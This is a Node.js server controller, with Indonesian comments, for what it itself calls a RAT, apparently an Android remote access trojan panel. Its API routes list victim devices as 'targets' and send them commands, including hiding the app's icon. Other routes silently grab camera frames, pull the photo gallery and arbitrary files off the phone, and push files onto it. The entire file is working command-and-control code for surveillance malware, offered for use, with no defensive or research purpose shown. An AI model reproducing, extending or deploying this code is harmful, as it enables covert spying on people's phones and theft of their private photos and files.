const crypto = require('crypto');
const { devices, cameraFrames, getIO, ratEvents, getDeviceListForUid, broadcastToUid } = require('../services/rat.service');
const logger = require('../utils/logger');
// Tema terakhir per device agar bisa diterapkan ulang setelah hideIcon(false)
// yang di sisi client selalu mengaktifkan kembali AliasDefault.
const selectedThemes = new Map();

const ratController = {
  // GET /api/list-targets
  listTargets: (req, res) => {
    const list = Object.entries(devices)
      .filter(([id, d]) => d.uid === req.uid)
      .map(([id, d]) => ({
        id: d.id,
        model: d.model || d.name || 'Unknown',
        name: d.name || d.model || 'Unknown',
        ip: d.ip || '0.0.0.0',
        battery: d.battery || 0,
        status: d.status || 'Offline',
        lastSeen: d.lastSeen || new Date().toISOString(),
        release: d.androidVersion || 'Unknown',
        androidVersion: d.androidVersion || 'Unknown'
      }));
    res.json(list);
  },

  // POST /api/command/:deviceId
  sendCommand: (req, res) => {
    const { deviceId } = req.params;
    const { command } = req.body;
    let { value } = req.body;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    if (command === 'getStatus') {
      // Client tidak memiliki handler 'getStatus'; segarkan daftar perangkat
      // untuk panel pemilik agar status terbaru langsung dikirim.
      broadcastToUid(req.uid, 'devices:update', getDeviceListForUid(req.uid));
      return res.json({ ok: true, command, deviceId });
    }

    // Client mem-parse value 'ttsSpeak' sebagai JSONObject
    // ({"text","lang","pitch","speed"}). Panel lama mengirim teks polos,
    // jadi bungkus di sini agar kompatibel.
    let themeToReapply = null;
    if (command === 'ttsSpeak') {
      const raw = String(value ?? '').trim();
      let isJsonObject = false;
      if (raw.startsWith('{')) {
        try {
          const parsed = JSON.parse(raw);
          isJsonObject = !!parsed && typeof parsed === 'object' && !Array.isArray(parsed);
        } catch (_) {
          isJsonObject = false;
        }
      }
      value = isJsonObject
        ? raw
        : JSON.stringify({ text: raw, lang: 'id', pitch: 1.0, speed: 1.0 });
    } else if (command === 'changeTheme') {
      value = String(value ?? '').trim().toLowerCase() || 'default';
      selectedThemes.set(deviceId, value);
    } else if (
      command === 'hideIcon' &&
      (value === false || String(value ?? '').trim().toLowerCase() === 'false')
    ) {
      const savedTheme = selectedThemes.get(deviceId);
      if (savedTheme && savedTheme !== 'default') themeToReapply = savedTheme;
    }

    io.to(`device:${deviceId}`).emit('command', { command, value: value || '' });
    if (themeToReapply) {
      setTimeout(() => {
        io.to(`device:${deviceId}`).emit('command', {
          command: 'changeTheme',
          value: themeToReapply
        });
      }, 150);
    }

    if (command === 'camera' || command === 'liveCamera') {
      delete cameraFrames[deviceId];
      let attempts = 0;
      const maxAttempts = 10;
      let frameReceived = false;
      const checkInterval = setInterval(() => {
        attempts++;
        const frame = cameraFrames[deviceId];
        if (frame) {
          clearInterval(checkInterval);
          frameReceived = true;
          logger.info('RAT', `Camera frame received for ${deviceId}`);
          res.json({ ok: true, command, deviceId, frame });
        } else if (attempts >= maxAttempts) {
          clearInterval(checkInterval);
          if (!frameReceived) {
            res.status(408).json({ error: 'Timeout waiting for camera frame' });
          }
        }
      }, 500);
      return;
    }

    res.json({ ok: true, command, deviceId });
  },

  // GET /api/get-response/:deviceId
  getResponse: (req, res) => {
    const { deviceId } = req.params;
    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    const data = target[1].lastResponse || {};
    res.json({ data });
  },

  // POST /api/download-file
  downloadFile: (req, res) => {
    const { deviceId, path: filePath } = req.body;
    const io = getIO();
    if (!deviceId || !filePath) return res.status(400).json({ error: 'Missing params' });

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    const reqId = crypto.randomBytes(8).toString('hex');
    let settled = false;

    const cleanup = () => {
      clearTimeout(timer);
      ratEvents.off('device:filedata', onFileData);
    };

    const onFileData = (data) => {
      if (!data || data.reqId !== reqId || settled) return;
      settled = true;
      cleanup();
      if (data.deviceId && data.deviceId !== deviceId) {
        return res.status(403).json({ error: 'Unauthorized' });
      }
      if (data.error || !data.base64) {
        return res.status(404).json({ error: data.error || 'File tidak ditemukan' });
      }
      res.json({
        status: 'success',
        content: data.base64,
        mime: data.mime || 'application/octet-stream',
        name: filePath.split('/').pop()
      });
    };

    const timer = setTimeout(() => {
      if (settled) return;
      settled = true;
      cleanup();
      res.status(408).json({ error: 'Timeout waiting for file' });
    }, 15000);

    ratEvents.on('device:filedata', onFileData);

    io.to(`device:${deviceId}`).emit('command', {
      command: 'downloadFile',
      value: JSON.stringify({ path: filePath, reqId })
    });
  },

  // POST /api/upload-file
  uploadFile: (req, res) => {
    const { deviceId, path, content } = req.body;
    const io = getIO();
    if (!deviceId || !path || !content) return res.status(400).json({ error: 'Missing params' });

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'uploadFile',
      value: JSON.stringify({ path, content })
    });
    res.json({ status: 'success' });
  },

  // POST /api/request-screenshot/:deviceId
  requestScreenshot: (req, res) => {
    const { deviceId } = req.params;
    const { facing } = req.body;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'camera',
      value: facing || 'front'
    });

    setTimeout(() => {
      const frame = cameraFrames[deviceId];
      if (frame) {
        res.json({ ok: true, frame });
      } else {
        res.status(404).json({ error: 'No frame received within timeout' });
      }
    }, 3000);
  },

  // GET /api/screenshot/:deviceId
  getScreenshot: (req, res) => {
    const { deviceId } = req.params;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    const frame = cameraFrames[deviceId];
    if (!frame) {
      io.to(`device:${deviceId}`).emit('command', {
        command: 'camera',
        value: 'front'
      });
      setTimeout(() => {
        const retryFrame = cameraFrames[deviceId];
        if (retryFrame) {
          res.json({ ok: true, frame: retryFrame });
        } else {
          res.status(404).json({ error: 'No frame available' });
        }
      }, 2500);
      return;
    }

    res.json({ ok: true, frame });
  },

  // GET /api/live-camera/:deviceId
  liveCamera: (req, res) => {
    const { deviceId } = req.params;
    const { facing } = req.query;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'camera',
      value: facing || 'front'
    });

    setTimeout(() => {
      const frame = cameraFrames[deviceId];
      if (frame) {
        res.json({ ok: true, frame });
      } else {
        res.status(404).json({ error: 'No frame received within timeout' });
      }
    }, 2000);
  },

  // GET /api/gallery/:deviceId
  getGallery: (req, res) => {
    const { deviceId } = req.params;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'getGallery',
      value: ''
    });

    let settled = false;

    const cleanup = () => {
      clearTimeout(timer);
      ratEvents.off('device:gallery', galleryListener);
    };

    const galleryListener = (data) => {
      if (!data || data.deviceId !== deviceId || settled) return;
      settled = true;
      cleanup();
      res.json({ photos: data.photos || [], error: data.error });
    };

    const timer = setTimeout(() => {
      if (settled) return;
      settled = true;
      cleanup();
      res.status(408).json({ error: 'Timeout waiting for gallery' });
    }, 20000);

    ratEvents.on('device:gallery', galleryListener);

    io.to(`device:${deviceId}`).emit('command', {
      command: 'getGallery',
      value: ''
    });
  }
};

module.exports = ratController;
